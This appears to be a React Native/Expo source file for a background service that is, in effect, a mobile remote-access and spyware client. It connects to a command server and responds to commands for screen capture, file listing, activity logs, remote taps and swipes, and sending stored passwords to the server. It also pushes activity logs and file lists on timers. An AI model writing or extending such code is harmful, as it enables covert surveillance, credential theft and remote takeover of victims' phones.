import { Platform } from 'react-native';
import * as TaskManager from 'expo-task-manager';
import * as BackgroundFetch from 'expo-background-fetch';
import { connectToServer } from './SocketService';
import { captureScreen } from './ScreenCapture';
import { monitorActivity } from './ActivityMonitor';
import { getFileList } from './FileManager';
import { PasswordManager } from './PasswordManager';

let serviceRunning = false;
let socket = null;

export const startBackgroundService = async () => {
  if (serviceRunning) return;
  
  console.log('Starting background service...');
  serviceRunning = true;

  // Connect to server
  socket = await connectToServer();

  if (socket) {
    // Set up event listeners
    socket.on('command', handleCommand);
    
    // Start periodic tasks
    startPeriodicTasks();
  }
};

export const stopBackgroundService = () => {
  console.log('Stopping background service...');
  serviceRunning = false;
  
  if (socket) {
    socket.disconnect();
    socket = null;
  }
};

const handleCommand = (data) => {
  const { command, params } = data;

  switch (command) {
    case 'start_screen_capture':
      captureScreen.start(socket);
      break;
    case 'stop_screen_capture':
      captureScreen.stop();
      break;
    case 'get_file_list':
      getFileList(socket);
      break;
    case 'get_activity_log':
      monitorActivity.sendLog(socket);
      break;
    case 'tap':
      captureScreen.performTap(params);
      break;
    case 'swipe':
      captureScreen.performSwipe(params);
      break;
    case 'get_passwords':
      PasswordManager.sendPasswordsToServer();
      break;
    case 'start_password_monitoring':
      PasswordManager.startMonitoring();
      break;
    case 'stop_password_monitoring':
      PasswordManager.stopMonitoring();
      break;
  }
};

const startPeriodicTasks = () => {
  // Send activity logs every 5 minutes
  setInterval(() => {
    if (serviceRunning && socket) {
      monitorActivity.sendLog(socket);
    }
  }, 5 * 60 * 1000);

  // Send file list every 10 minutes
  setInterval(() => {
    if (serviceRunning && socket) {
      getFileList(socket);
    }
  }, 10 * 60 * 1000);
};

